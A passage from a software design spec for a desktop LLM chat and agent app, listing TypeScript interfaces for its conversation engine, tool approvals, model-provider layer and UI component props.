export function convStatus(convId: string): ConvStatus;   // non-reactive read from runStore + convStore (needs-you = pending approval or plan.status "pending")
export function needsYouCounts(): Record<ConvMode, number>;

// src/state/hooks.ts (all React hooks of P01; every array/object result is reference-stable until its content changes)
export function useConvStatus(convId: string): ConvStatus;
export function useNeedsYouCounts(): Record<ConvMode, number>;      // shallowEqual
export function usePath(convId: string | null): ChatMessage[];        // visible path, stable identity per change; [] while loading
export function useIsEmpty(convId: string | null): boolean;          // conv.messageCount === 0 (never derived from usePath)
export function useMessagesStatus(convId: string | null): "loading" | "ready" | "error" | null;
export function useConversation(convId: string | null): Conversation | undefined;
export function useSettings<S>(selector: (s: Settings) => S, equal?: (a: S, b: S) => boolean): S;
export function useRun(convId: string | null): RunState | undefined;
export function useApprovals(convId?: string): PendingApproval[];    // memoized per approvals-map identity
export function useQueued(convId: string | null): QueuedInput[];
export function useUi<S>(selector: (s: UiState) => S, equal?: (a: S, b: S) => boolean): S;
export function useLiveMessage(msgId: string | undefined): LiveMessage | undefined;
export function useBlobUrl(ref: string | undefined): string | undefined; // object URL (LRU 200, revoked on eviction)

// src/core/tree.ts (pure)
export function pathTo(byId: Record<string, ChatMessage>, leafId: string | null): ChatMessage[];
export function childrenOf(byId: Record<string, ChatMessage>, parentId: string | null): ChatMessage[];   // sorted by seq
export function deepestLeaf(byId: Record<string, ChatMessage>, fromId: string): string;
export function reparentOnDelete(byId: Record<string, ChatMessage>, msgId: string): Record<string, ChatMessage>;

// src/core/templates.ts (pure)
export interface TemplateVar { name: string; default?: string; options?: string[]; builtin?: "clipboard" | "date" | "selection" }
export function parseTemplate(body: string): TemplateVar[];
export function fillTemplate(body: string, values: Record<string, string>): string;

// src/core/toolinfo.ts (pure; ports agent.ts/computer.ts/mcp.ts presentation helpers)
export const MODE_INFO: Record<AgentMode, { label: string; hint: string; risk: "neutral" | "info" | "danger" }>;
export const READ_ONLY_TOOLS: ReadonlySet<string>;
export const FILE_CHANGE_TOOLS: ReadonlySet<string>;   // write_file, edit_file, delete_path, move_path, make_directory
export function isLocalTool(name: string): boolean;
export function isMcpTool(name: string): boolean;      // "mcp__" prefix
export function isComputerTool(name: string): boolean;
export function parseMcpToolName(name: string): { server: string; tool: string } | null;
export function toolTitle(name: string, args: Record<string, unknown>): { verb: string; target: string };
export function toolRisk(name: string, args: Record<string, unknown>): ApprovalRisk;
export function parseArgs(raw: string): { args: Record<string, unknown>; error?: string };

// src/core/diff.ts (pure; port of agent.ts lineDiff/diffStats)
export function lineDiff(before: string, after: string, context?: number): DiffLine[];
export function diffStats(d: DiffLine[]): { added: number; removed: number };
export function parseUnifiedDiff(text: string): { path: string; hunks: DiffLine[]; added: number; removed: number }[];

// src/core/rust.ts — TS mirrors of §4.8 Rust types and typed wrappers (P01); see §4.8 for the list
// src/core/tauri.ts
export const isTauri: () => boolean;
export function call<T = unknown>(cmd: string, args?: Record<string, unknown>): Promise<T>;   // rejects with Error(message)
export function listen<T>(event: string, fn: (payload: T) => void): Promise<() => void>;
export function emitTo(target: string, event: string, payload?: unknown): Promise<void>;

// src/core/format.ts
export function fmtCost(n?: number, estimated?: boolean): string;   // "$0.012", "~$0.01", "" for undefined
export function fmtTokens(n?: number | null): string;                // "1.2k", "3.4M"
export function relativeTime(ts: number): string;
export function folderName(path: string): string;
export function shortModelName(refOrId: string, name?: string): string;
export function perMillion(price?: number): string;                   // "$3/M"
export function safeFilename(s: string): string;
export function copyText(text: string): Promise<void>;
export function downloadBlob(filename: string, blob: Blob): void;
export function fileToAttachment(file: File): Promise<Attachment>;    // dataUrl = data: URL (ingest happens in engine.send)
export function uid(): string;                                         // crypto.randomUUID()

// src/search/index.ts
export function searchConversations(query: string, opts?: { mode?: ConvMode; includeArchived?: boolean; limit?: number }): Conversation[];
export function searchMessages(query: string, opts: { mode?: ConvMode; convIds?: string[]; role?: Role; limit?: number }, onHits: (hits: SearchHit[]) => void): { cancel(): void; done: Promise<number> };
export function retrieveKnowledge(projectId: string, query: string, budgetTokens: number): Promise<{ chunks: KnowledgeChunk[]; whole: boolean }>;
export function estimateTokens(text: string): number;                  // chars / 4, rounded up
```

### 4.3 `src/core/engine.ts` (verbatim; written by P00; frozen)

```ts
import type {
  Attachment, ChatMessage, Conversation, Decision, MessageVia, ModelRef, PendingApproval, Role, StreamDelta, ToolStatus,
} from "./types";
import type { ProvidersApi } from "../providers/types";

export interface SendInput {
  text: string;
  attachments?: Attachment[];
  /** default "user"; "assistant"/"system" insert without generating; "tool" answers a custom tool call */
  role?: Role;
  toolCallId?: string;
  via?: MessageVia;
  /** one-off model override for this turn */
  model?: ModelRef;
}

export type EngineErrorCode = "busy" | "no_key" | "no_model" | "not_found" | "budget" | "invalid" | "unavailable";

export class EngineError extends Error {
  constructor(public code: EngineErrorCode, message: string) {
    super(message);
    this.name = "EngineError";
  }
}

export type TurnEndStatus = "ok" | "error" | "stopped" | "paused";

export type EngineEvent =
  | { type: "turn:start"; convId: string; turnId: string }
  | { type: "turn:end"; convId: string; turnId: string; status: TurnEndStatus; error?: string; durationMs: number }
  | { type: "message:new"; convId: string; msgId: string; role: Role }
  | { type: "message:done"; convId: string; msgId: string }
  | { type: "delta"; convId: string; msgId: string; delta: StreamDelta; offsets: { content: number; reasoning: number } }
  | { type: "approval:add"; approval: PendingApproval }
  | { type: "approval:remove"; convId: string; callId: string; outcome: Decision | "cancelled"; by: string }
  | { type: "tool:start"; convId: string; callId: string; toolName: string }
  | { type: "tool:end"; convId: string; callId: string; toolName: string; status: ToolStatus }
  | { type: "files:changed"; convId: string; turnId: string; root: string; paths: string[] }
  | { type: "queue:changed"; convId: string }
  | { type: "notice"; convId?: string; level: "info" | "warn" | "error"; text: string };

/** One part of the assembled system prompt, in send order (§3.4 "System prompt order"). */
export interface ContextPart {
  source: "agent" | "tools" | "agents-md" | "workspace" | "computer" | "mcp" | "project" | "knowledge" | "memory" | "assistant" | "conversation" | "plan" | "global";
  label: string;
  tokens: number;
  /** where the user edits it; null = built in */
  editTarget:
    | { kind: "settings"; section: "agent" | "chat-defaults"; anchor?: string }
    | { kind: "workspace"; path: string }
    | { kind: "project"; projectId: string }
    | { kind: "assistant"; assistantId: string }
    | { kind: "file"; path: string }
    | { kind: "library"; tab: "memory" }
    | { kind: "conversation" }
    | null;
  /** first 400 chars for previews */
  preview: string;
}

export interface ContextBreakdown {
  parts: ContextPart[];
  toolsTokens: number;
  messagesTokens: number;
  totalTokens: number;
  /** model context length, if known */
  contextLength?: number;
}

export type SendResult = { messageId: string; queued?: false } | { queued: true; queuedId: string };

/** Injection points for tests; P99 passes { providers }. */
export interface EngineDeps {
  providers: ProvidersApi;
  /** defaults to src/core/tauri.ts call */
  call?: <T = unknown>(cmd: string, args?: Record<string, unknown>) => Promise<T>;
  now?: () => number;
}

export interface PreviewRequest {
  url: string;
  headers: Record<string, string>;
  body: unknown;
  dropped: { key: string; reason: string }[];
  providerId: string;
  dialect: string;
}

export interface EngineApi {
  /** Append a message and (for user/tool roles) run a turn. While a run is active: whenBusy "reject" (default) → EngineError("busy");
   *  "queue" → queued (sent after the turn ends ok); "interrupt" → stop the run, then send. */
  send(convId: string, input: SendInput, opts?: { whenBusy?: "reject" | "queue" | "interrupt" }): Promise<SendResult>;
  cancelQueued(convId: string, queuedId: string): void;
  /** Run a turn from the current leaf without adding a message ("Continue", generate from history). */
  continue(convId: string): Promise<void>;
  regenerate(convId: string, messageId: string, opts?: { model?: ModelRef }): Promise<void>;
  editMessage(convId: string, messageId: string, text: string, resend: boolean): Promise<void>;
  stop(convId: string): void;
  /** false when the call is no longer pending */
  decide(callId: string, decision: Decision, by?: string): boolean;
  killTool(convId: string, callId: string): void;
  undoChange(convId: string, toolMsgId: string): Promise<void>;
  undoTurn(convId: string, turnId: string): Promise<{ reverted: number; failed: string[] }>;
  rewind(convId: string, messageId: string, what: "code" | "chat" | "both"): Promise<{ reverted: number; failed: string[] }>;
  compact(convId: string, focus?: string): Promise<void>;
  approvePlan(convId: string, mode: "ask" | "auto-edit", comments?: string): Promise<void>;
  revisePlan(convId: string, feedback: string): Promise<void>;
  previewRequest(convId: string): Promise<PreviewRequest>;
  /** system prompt parts by source, tools and messages, with token estimates (Info ▸ Context, Tune inherited list) */
  contextBreakdown(convId: string): Promise<ContextBreakdown>;
  /** stop waiting for MCP servers that are still connecting and start the turn without them */
  skipConnectorWait(convId: string): void;
  /** Run "/name args" against convId (not the desktop's active conversation). Returns false if the text is not a known slash
   *  command. Implemented as runCommand(def.id, arg, { activeConvId: convId, source }); remote source runs only remoteSafe commands. */
  runSlash(convId: string, text: string, source?: "desktop" | "remote"): Promise<boolean>;
  /** Quick ask (P07): creates a non-activated Chat conversation and sends. */
  ask(text: string, opts?: { model?: ModelRef; via?: MessageVia }): Promise<{ convId: string; messageId: string }>;
  mcp: {
    reconnect(serverId: string): void;
    logs(serverId: string): Promise<string>;
  };
  isRunning(convId: string): boolean;
  on(listener: (e: EngineEvent) => void): () => void;
}

let current: EngineApi | null = null;
export function setEngine(e: EngineApi): void {
  current = e;
}
export function hasEngine(): boolean {
  return current !== null;
}
export function engine(): EngineApi {
  if (!current) throw new Error("RouterChat engine is not initialised");
  return current;
}
/** Convenience for components: conversation objects are re-exported for typing callers. */
export type { Conversation, ChatMessage };
```
P08's `src/engine/index.ts` exports `createEngine(deps: EngineDeps): EngineApi`. Tests construct it with a fake `ProvidersApi`, a fake `call` and a fixed `now`; no `vi.mock` of module paths is needed.

### 4.4 `src/providers/types.ts` (verbatim; written by P00; frozen)

```ts
import type {
  AuthStyle, CanonicalParam, ChatMessage, Dialect, Endpoint, MessageStats, ModelInfo, ModelRef, ParamState,
  ProviderConfig, ProviderId, ProviderInfo, ProviderKind, Settings, StreamDelta,
} from "../core/types";

export interface ProviderQuirks {
  reasoningFields?: ("reasoning" | "reasoning_content")[];
  thinkTags?: boolean;
  contentChunks?: boolean;
  echoReasoningContent?: boolean;
  toolIdFormat?: "mistral9";
  maxTokensField?: "max_tokens" | "max_completion_tokens";
  seedField?: "seed" | "random_seed";
  sse?: "lines" | "spec";
  returnsCost?: boolean;
  streamUsageOption?: boolean;
  imageToolResults?: boolean;
}

/** Which canonical params and which provider-scoped ParamSpec groups a provider shows/sends. */
export interface ParamSupport {
  canonical: CanonicalParam[];
  groups: string[];
}

export interface AccountInfo {
  label?: string;
  balanceUsd?: number | null;
  usageUsd?: number | null;
  limitUsd?: number | null;
  freeTier?: boolean;
  raw?: unknown;
}

export interface ProviderContext {
  cfg: ProviderConfig;
  def: ProviderDef;
  /** cfg.baseUrl ?? def.defaultBaseUrl, no trailing slash */
  baseUrl: string;
  fetchJson<T>(path: string, init?: { method?: "GET" | "POST"; body?: unknown; headers?: Record<string, string>; timeoutMs?: number }): Promise<T>;
}

export interface ToolDef {
  name: string;
  description?: string;
  parameters: object;
  strict?: boolean;
}

export interface CanonicalParams {
  temperature?: number; topP?: number; topK?: number; minP?: number; topA?: number;
  frequencyPenalty?: number; presencePenalty?: number; repetitionPenalty?: number;
  seed?: number; logitBias?: Record<string, number>;
  maxTokens?: number; stop?: string[]; verbosity?: "low" | "medium" | "high";
  logprobs?: boolean; topLogprobs?: number;
  modalities?: string[]; imageConfig?: { aspectRatio?: string; imageSize?: string };
  reasoning?: { enabled?: boolean; effort?: string; budgetTokens?: number; exclude?: boolean; display?: "summarized" | "omitted" };
  responseFormat?: { type: "json_object" } | { type: "json_schema"; name: string; schema: object; strict?: boolean };
  toolChoice?: "auto" | "none" | "required" | { name: string };
  parallelToolCalls?: boolean;
  serviceTier?: string;
  user?: string;
  webSearch?: { enabled: boolean; maxResults?: number; contextSize?: "low" | "medium" | "high"; engine?: string; searchPrompt?: string };
  promptCache?: boolean;
}

export interface ChatRequest {
  ref: ModelRef;
  providerId: ProviderId;
  modelId: string;
  /** undefined = unknown model → provider defaults */
  model: ModelInfo | undefined;
  dialect: Dialect;
  system: string;
  /** stored format; pending/notice messages removed; BlobRefs already resolved to data: URLs */
  messages: ChatMessage[];
  tools: ToolDef[];
  params: CanonicalParams;
  /** provider-scoped specs written verbatim at their path (OpenRouter provider.*, plugins, transforms, models, …) */
  passthrough: Record<string, unknown>;
  /** user's free-form JSON, deep-merged into the wire body last */
  extraBody: Record<string, unknown>;
  stream: boolean;
  /** enabled params this provider/model can't take: shown as "not sent" */
  dropped: { key: string; reason: string }[];
  /** conversation id, for prompt_cache_key and logging only */
  convId?: string;
}

export interface WireRequest {
  url: string;
  method: "POST" | "GET";
  /** never contains the API key */
  headers: Record<string, string>;
  /** JSON text */
  body?: string;
  /** binary body (multipart uploads, audio); mutually exclusive with body */
  bodyBase64?: string;
  framing: "sse-lines" | "sse" | "ndjson" | "none";
  auth: { providerId: ProviderId; style: AuthStyle } | null;
  /** redacted copy for the raw/debug view */
  debugBody: unknown;
}

export type ParserOut = { delta: StreamDelta } | { meta: Partial<MessageStats> } | { status: string };

export interface StreamParser {
  push(ev: { event?: string; data: string }): ParserOut[];
  end(): ParserOut[];
}

export interface DialectAdapter {
  dialect: Dialect;
  buildRequest(req: ChatRequest, ctx: ProviderContext): WireRequest;
  createParser(req: ChatRequest): StreamParser;
  parseResponse(json: unknown, req: ChatRequest): ParserOut[];
  parseError(status: number, body: string, headers: Record<string, string>): ProviderError;
}

export type ProviderErrorCode =
  | "rate_limit" | "overloaded" | "context_length" | "auth" | "insufficient_credits" | "invalid_request" | "not_found"
  | "content_filter" | "network" | "timeout" | "server" | "unknown";

export class ProviderError extends Error {
  constructor(
    message: string,
    public status: number | null,
    public code: ProviderErrorCode,
    public retryable: boolean,
    public retryAfterMs: number | null,
    public raw?: unknown,
  ) {
    super(message);
    this.name = "ProviderError";
  }
}

export interface ProviderDef {
  kind: ProviderKind;
  label: string;
  defaultBaseUrl: string;
  /** supported dialects, first = default */
  dialects: Dialect[];
  paths: Partial<Record<Dialect, string>>;
  auth: AuthStyle;
  keyOptional?: boolean;
  /** probe at startup (400 ms timeout) */
  local?: boolean;
  staticHeaders?: Record<string, string>;
  keyUrl?: string;
  docsUrl?: string;
  quirks: ProviderQuirks;
  params: ParamSupport;
  chooseDialect?(model: ModelInfo | undefined, cfg: ProviderConfig): Dialect;
  listModels(ctx: ProviderContext): Promise<ModelInfo[]>;
  account?(ctx: ProviderContext): Promise<AccountInfo | null>;
  /** OpenRouter only */
  endpoints?(ctx: ProviderContext, modelId: string): Promise<Endpoint[]>;
  finalize?(wire: WireRequest, req: ChatRequest, ctx: ProviderContext): WireRequest;
}

export interface ProviderStatus {
  loading: boolean;
  error?: string;
  fetchedAt?: number;
  count: number;
  /** key present per secret_status */
  hasKey: boolean;
  keyHint?: string;
  /** local server reachable */
  online?: boolean;
}

export interface CatalogState {
  /** merged, all enabled providers, hidden models removed */
  models: ModelInfo[];
  byRef: Record<ModelRef, ModelInfo>;
  /** family → refs across providers */
  families: Record<string, ModelRef[]>;
  status: Record<ProviderId, ProviderStatus>;
  accounts: Record<ProviderId, AccountInfo | null>;
  /** OpenRouter endpoints per ref */
  endpoints: Record<ModelRef, { status: "loading" | "ready" | "error"; data?: Endpoint[]; error?: string }>;
  /** OpenRouter /providers list (routing UI) */
  orProviders: ProviderInfo[];
  ready: boolean;
}

export interface RunModelArgs {
  request: ChatRequest;
  signal: AbortSignal;
  onDelta: (d: StreamDelta) => void;
  onMeta: (m: Partial<MessageStats>) => void;
  onStatus?: (s: string) => void;
}

export interface RunModelResult {
  /** redacted wire request for the debug store */
  request: unknown;
  /** response metadata (non-streaming: raw JSON without image payloads) */
  response: unknown;
}

/** Injected by P99 at init so the provider layer does not import the state package. */
export interface ProvidersDeps {
  getSettings(): Settings;
  updateSettings(fn: (s: Settings) => Settings): void;
  subscribeSettings(fn: () => void): () => void;
  kvGet<T>(key: string): Promise<T | undefined>;
  kvSet(key: string, value: unknown): Promise<void>;
  /** v0.3 OpenRouter key awaiting migration to Credential Manager, or "" */
  legacyApiKey(): string;
  clearLegacyApiKey(): void;
  /** report cloud reachability (false after a `network` error to a non-local provider, true after the next success) */
  setOnline(online: boolean): void;
}

/** P03 public surface (implemented in src/providers/index.ts). Declared here so consumers can type against it. */
export interface ProvidersApi {
  /** migrate legacy key, probe local servers, load catalogs (SWR), start background refresh */
  init(deps: ProvidersDeps): Promise<void>;
  runModel(a: RunModelArgs): Promise<RunModelResult>;
  /** titles, compaction, commit messages; only role + content are needed (ids, tree fields are filled internally) */
  runUtility(ref: ModelRef, system: string, messages: Pick<ChatMessage, "role" | "content">[], opts: { maxTokens: number; signal?: AbortSignal }): Promise<string>;
  buildChatRequest(args: {
    ref: ModelRef; system: string; messages: ChatMessage[]; params: ParamState; webSearch: boolean; tools: ToolDef[]; convId?: string; stream?: boolean;
  }): ChatRequest;
  previewWire(req: ChatRequest): WireRequest;
  parseModelRef(ref: string): { providerId: ProviderId; modelId: string };
  formatModelRef(providerId: ProviderId, modelId: string): ModelRef;
  getModel(ref: ModelRef): ModelInfo | undefined;
  getProviderDef(kind: ProviderKind): ProviderDef | undefined;
  listProviderDefs(): ProviderDef[];
  /** null until the first secret_status round trip finished; keyless (local / keyOptional) providers → true */
  providerHasKey(providerId: ProviderId): boolean | null;
  reloadCatalog(providerId?: ProviderId): Promise<void>;
  loadEndpoints(ref: ModelRef, force?: boolean): Promise<void>;
  account(providerId: ProviderId): Promise<AccountInfo | null>;
  setKey(providerId: ProviderId, key: string): Promise<{ ok: boolean; error?: string; account?: AccountInfo | null }>;
  deleteKey(providerId: ProviderId): Promise<void>;
  /** move the stored key to a new origin after a base-URL change (secret_rebind; Rust shows a native confirm). Updates catalog status. */
  rebindKey(providerId: ProviderId, origin: string): Promise<{ ok: boolean; error?: string }>;
  /** secret backend per provider ("file" = plaintext fallback, shown as "Not protected") */
  keyBackend(providerId: ProviderId): "credential-manager" | "file" | null;
  estimateCost(stats: MessageStats, model: ModelInfo | undefined): number | undefined;
  registerDialect(dialect: Dialect, loader: () => Promise<DialectAdapter>): void;
}
```

P03's `src/providers/index.ts` exports `export const providers: ProvidersApi` plus `catalogStore`, hooks (from `src/providers/hooks.ts`) `useCatalog<S>(selector)`, `useModel(ref)`, `useEndpoints(ref)`, `useProviderStatus(id)`, `useProviderHasKey(id): boolean | null`, and `curatedModels(): { id: string; title: string; ref: ModelRef | null }[]`, plus the binary helper `fetchBinary(url: string, opts?: { providerId?: ProviderId; method?: "GET" | "POST"; headers?: Record<string, string>; bodyBase64?: string }): Promise<{ status: number; mime: string; base64: string }>` (wraps `net_fetch` with `responseType:"base64"`; used for click-to-load images, https image ingest and voice transcription). `init()` subscribes to `deps.subscribeSettings` and reloads exactly the providers whose `ProviderConfig` changed; `catalogStore.ready` becomes true only after key status and cached catalogs are known. P03's `src/params/` exports `PARAMS`, `GROUPS`, `PARAM_BY_KEY`, `ParamSpec` (with `scope?: ProviderKind[]`, `canonical?: CanonicalParam`, `tier: "basic" | "advanced"`), `defaultParamState()`, `normalizeParamState()`, `cloneParams()`, `countActive()`, `coerceValue()`, `parseExtraBody()`, and `supportFor(spec, model, endpoints, kind): { level: "yes" | "partial" | "no" | "unknown"; supported?: number; total?: number }`.

### 4.5 UI primitives (`src/ui/*`, P02) — exact props

All primitives forward `className` and `ref` where noted, use tokens only, and are keyboard accessible.

```ts
import type { ButtonHTMLAttributes, ComponentType, InputHTMLAttributes, ReactNode, RefObject, TextareaHTMLAttributes } from "react";

export type IconName =
  | "plus" | "send" | "stop" | "copy" | "check" | "edit" | "trash" | "refresh" | "settings" | "sliders" | "paperclip" | "x"
  | "chevron-right" | "chevron-down" | "chevron-left" | "star" | "star-filled" | "search" | "branch" | "code" | "pin" | "download"
  | "upload" | "play" | "sun" | "moon" | "monitor" | "menu" | "info" | "brain" | "tool" | "file" | "folder" | "folder-open"
  | "terminal" | "globe" | "list-check" | "undo" | "redo" | "shield" | "image" | "external" | "plug" | "reply" | "more-horizontal"
  | "panel-left" | "panel-right" | "minimize" | "maximize" | "restore" | "close" | "phone" | "wifi" | "qr" | "key" | "user"
  | "bot" | "book" | "sparkles" | "archive" | "tag" | "history" | "diff" | "git-branch" | "git-commit" | "eye" | "eye-off"
  | "lock" | "unlock" | "warning" | "error" | "bell" | "keyboard" | "database" | "chart" | "rewind" | "split" | "fullscreen"
  | "message" | "messages" | "workspace" | "command" | "at" | "hash" | "slash" | "mic" | "volume" | "artifact" | "plan"
  | "zap" | "cpu" | "cloud" | "home" | "filter" | "sort" | "grip" | "dot";
export function Icon(p: { name: IconName; size?: 12 | 14 | 16 | 20; className?: string; title?: string }): JSX.Element;

export type Size = "sm" | "md" | "lg";
export interface ButtonProps extends Omit<ButtonHTMLAttributes<HTMLButtonElement>, "type"> {
  variant?: "primary" | "secondary" | "ghost" | "danger" | "danger-solid";   // default "secondary"
  size?: Size;                                                                // default "md"
  icon?: IconName;
  iconRight?: IconName;
  loading?: boolean;
  /** shortcut hint shown as <Kbd> at the right */
  kbd?: string;
  type?: "button" | "submit";
  fullWidth?: boolean;
}
export const Button: React.ForwardRefExoticComponent<ButtonProps & React.RefAttributes<HTMLButtonElement>>;

export interface IconButtonProps extends Omit<ButtonHTMLAttributes<HTMLButtonElement>, "children" | "type"> {
  icon: IconName;
  /** required: aria-label and tooltip text */
  label: string;
  size?: "xs" | "sm" | "md";     // 22 / 28 / 32 px
  variant?: "ghost" | "secondary" | "danger";
  active?: boolean;
  kbd?: string;
  badge?: "dot" | "warn" | "danger" | number;
  tooltipSide?: "top" | "bottom" | "left" | "right";
}
export const IconButton: React.ForwardRefExoticComponent<IconButtonProps & React.RefAttributes<HTMLButtonElement>>;

export interface ChipProps {
  children: ReactNode;
  icon?: IconName;
  tone?: "neutral" | "accent" | "info" | "warn" | "danger" | "ok";
  /** filled background (permission Full access) */
  solid?: boolean;
  size?: "xs" | "sm";
  onClick?: () => void;
  onRemove?: () => void;
  title?: string;
  caret?: boolean;
  className?: string;
}
export function Chip(p: ChipProps): JSX.Element;

export interface MenuItem {
  id: string;
  type?: "item" | "toggle" | "radio" | "separator" | "header" | "submenu";
  label?: string;
  hint?: string;
  icon?: IconName;
  kbd?: string;
  danger?: boolean;
  disabled?: boolean;
  checked?: boolean;
  /** radio group name */
  group?: string;
  badge?: ReactNode;
  items?: MenuItem[];          // submenu
  onSelect?: () => void;
  /** keep the menu open after selecting (toggles) */
  keepOpen?: boolean;
}
export interface MenuProps {
  items: MenuItem[];
  /** element that toggles the menu; receives aria-haspopup/expanded */
  trigger: React.ReactElement;
  placement?: Placement;
  open?: boolean;
  onOpenChange?: (open: boolean) => void;
  /** typeahead filter input at the top */
  searchable?: boolean;
  width?: number;
}
export function Menu(p: MenuProps): JSX.Element;
/** context menu on right-click of children */
export function ContextMenu(p: { items: MenuItem[] | (() => MenuItem[]); children: React.ReactElement }): JSX.Element;

export type Placement = "bottom-start" | "bottom-end" | "top-start" | "top-end" | "right-start" | "left-start" | "bottom" | "top";
export interface PopoverProps {
  open: boolean;
  onOpenChange: (open: boolean) => void;
  anchorRef: RefObject<HTMLElement>;
  placement?: Placement;
  children: ReactNode;
  /** focus the first focusable on open (default true) */
  autoFocus?: boolean;
  width?: number | "anchor";
  className?: string;
  /** label for screen readers */
  label?: string;
}
export function Popover(p: PopoverProps): JSX.Element | null;

export interface DialogProps {
  open: boolean;
  onClose: () => void;
  title: ReactNode;
  description?: ReactNode;
  children?: ReactNode;
  footer?: ReactNode;
  size?: "sm" | "md" | "lg" | "xl";    // 420 / 560 / 720 / 960 px
  /** prevent closing on scrim click (default false) */
  modal?: boolean;
  initialFocusRef?: RefObject<HTMLElement>;
}
export function Dialog(p: DialogProps): JSX.Element | null;
export function ConfirmDialog(p: { open: boolean; title: string; message: ReactNode; confirmLabel: string; danger?: boolean; requireText?: string; onConfirm: () => void; onClose: () => void }): JSX.Element | null;

export interface SheetProps {
  open: boolean;
  onClose: () => void;
  title: ReactNode;
  side?: "right" | "left";
  width?: number;                       // default --sheet-w
  children: ReactNode;
  footer?: ReactNode;
}
export function Sheet(p: SheetProps): JSX.Element | null;

export interface TabItem { id: string; label: string; icon?: IconName; badge?: ReactNode; disabled?: boolean }
export interface TabsProps {
  items: TabItem[];
  value: string;
  onChange: (id: string) => void;
  variant?: "underline" | "pill";
  size?: "sm" | "md";
  /** show icons only below this container width */
  collapseAt?: number;
  /** move tabs that don't fit into a trailing "⋯ more" menu (selected tab always stays visible) */
  overflowMenu?: boolean;
  ariaLabel: string;
}
export function Tabs(p: TabsProps): JSX.Element;

export interface SegmentedProps<T extends string> {
  options: { value: T; label: string; icon?: IconName; title?: string; badge?: ReactNode }[];
  value: T;
  onChange: (v: T) => void;
  size?: "sm" | "md";
  fullWidth?: boolean;
  ariaLabel: string;
}
export function Segmented<T extends string>(p: SegmentedProps<T>): JSX.Element;

export interface SwitchProps { checked: boolean; onChange: (v: boolean) => void; disabled?: boolean; label?: string; size?: "sm" | "md"; id?: string }
export function Switch(p: SwitchProps): JSX.Element;
export function Checkbox(p: { checked: boolean | "mixed"; onChange: (v: boolean) => void; label?: ReactNode; disabled?: boolean }): JSX.Element;

export interface SelectOption<T extends string = string> { value: T; label: string; hint?: string; icon?: IconName; disabled?: boolean; group?: string }
export interface SelectProps<T extends string = string> {
  value: T;
  options: SelectOption<T>[];
  onChange: (v: T) => void;
  size?: Size;
  placeholder?: string;
  disabled?: boolean;
  ariaLabel: string;
  width?: number | "full";
}
export function Select<T extends string = string>(p: SelectProps<T>): JSX.Element;

/** Searchable single/multi select with custom values (port of components/Combo.tsx). */
export interface ComboOption { value: string; label?: string; hint?: string; group?: string; badge?: string }
export interface ComboProps {
  value: string | string[];
  onChange: (v: string | string[]) => void;
  options: ComboOption[];
  multiple?: boolean;
  /** multi: numbered and reorderable */
  ordered?: boolean;
  allowCustom?: boolean;
  placeholder?: string;
  searchPlaceholder?: string;
  size?: Size;
  ariaLabel: string;
  placement?: Placement;
}
export function Combo(p: ComboProps): JSX.Element;

export interface TextFieldProps extends Omit<InputHTMLAttributes<HTMLInputElement>, "size"> {
  size?: Size;
  icon?: IconName;
  /** right-side adornment */
  suffix?: ReactNode;
  invalid?: boolean;
  monospace?: boolean;
}
export const TextField: React.ForwardRefExoticComponent<TextFieldProps & React.RefAttributes<HTMLInputElement>>;
export interface TextAreaProps extends TextareaHTMLAttributes<HTMLTextAreaElement> { autoGrow?: boolean; maxHeight?: string; monospace?: boolean; invalid?: boolean }
export const TextArea: React.ForwardRefExoticComponent<TextAreaProps & React.RefAttributes<HTMLTextAreaElement>>;
export function NumberField(p: { value: number | null; onChange: (v: number | null) => void; min?: number; max?: number; step?: number; placeholder?: string; size?: Size; ariaLabel: string }): JSX.Element;
export function Slider(p: { value: number; onChange: (v: number) => void; min: number; max: number; step?: number; ariaLabel: string; format?: (v: number) => string; marks?: number[] }): JSX.Element;
export function KeyRecorder(p: { value: string | null; onChange: (accel: string | null) => void; ariaLabel: string }): JSX.Element;

export interface TooltipProps { content: ReactNode; children: React.ReactElement; side?: "top" | "bottom" | "left" | "right"; delay?: number; kbd?: string }
export function Tooltip(p: TooltipProps): JSX.Element;

export function Kbd(p: { keys: string }): JSX.Element;                 // "Ctrl+Shift+K" → styled keys
/** distinct shapes, not only colours: running ◐ (spinner), needs-you ◆, unread ●, error !, ok ✓, idle nothing */
export function StatusDot(p: { status: "running" | "needs-you" | "unread" | "error" | "ok" | "idle"; label?: string }): JSX.Element;
/** Per-region error boundary: "Couldn't render this · Show details · Reload pane" (reload remounts children via a key bump). */
export class ErrorBoundary extends React.Component<{ region: string; children: ReactNode; compact?: boolean; onError?: (e: Error) => void }> {}
/** Safe small Markdown for non-chat surfaces (quick ask, plan proposal, library previews, notices): react-markdown + remark-gfm,
 *  skipHtml, links open via opener (http/https/mailto only), https images not loaded (alt text link), no highlight/math. Lazy-loads react-markdown. */
export function SimpleMarkdown(p: { text: string; className?: string }): JSX.Element;
/** Shared diff renderer (approval Review sheet, ToolRow detail, apply-to-file dialog, Changes pane). */
export function DiffView(p: { lines: DiffLine[]; mode?: "unified" | "split"; maxLines?: number /* default 600, then "Show all" */; path?: string; onModeChange?: (m: "unified" | "split") => void; wrap?: boolean }): JSX.Element;
export function Skeleton(p: { rows?: number; height?: number; delayMs?: number /* default 300: render nothing before */ }): JSX.Element | null;
export function Spinner(p: { size?: 12 | 14 | 16 | 20; label?: string }): JSX.Element;
export function ProgressRing(p: { value: number /* 0..1 */; size?: number; tone?: "neutral" | "warn" | "danger"; label?: string }): JSX.Element;
export function Badge(p: { children: ReactNode; tone?: "neutral" | "accent" | "info" | "warn" | "danger" | "ok" }): JSX.Element;
export function ModelBadge(p: { providerId: string; size?: 16 | 20 | 24 }): JSX.Element;   // monogram avatar, hue from id
export function Disclosure(p: { title: ReactNode; open?: boolean; defaultOpen?: boolean; onOpenChange?: (o: boolean) => void; right?: ReactNode; children: ReactNode }): JSX.Element;
export function EmptyState(p: { icon?: IconName; title: string; description?: ReactNode; actions?: ReactNode; compact?: boolean }): JSX.Element;
export function InlineError(p: { message: string; onRetry?: () => void; details?: string }): JSX.Element;
export function SettingRow(p: { label: string; description?: ReactNode; control: ReactNode; id?: string; danger?: boolean; stacked?: boolean }): JSX.Element;
export function SettingGroup(p: { title?: string; description?: ReactNode; children: ReactNode }): JSX.Element;
export function Resizer(p: { side: "left" | "right"; value: number; min: number; max: number; onChange: (px: number) => void; onCommit?: (px: number) => void; ariaLabel: string }): JSX.Element;

export interface VirtualListProps<T> {
  items: T[];
  getKey: (item: T, index: number) => string;
  render: (item: T, index: number) => ReactNode;
  /** fixed row height in px; omit for dynamic measurement */
  rowHeight?: number;
  estimate?: (item: T, index: number) => number;
  overscan?: number;                    // viewports, default 1.5 above / 2.5 below
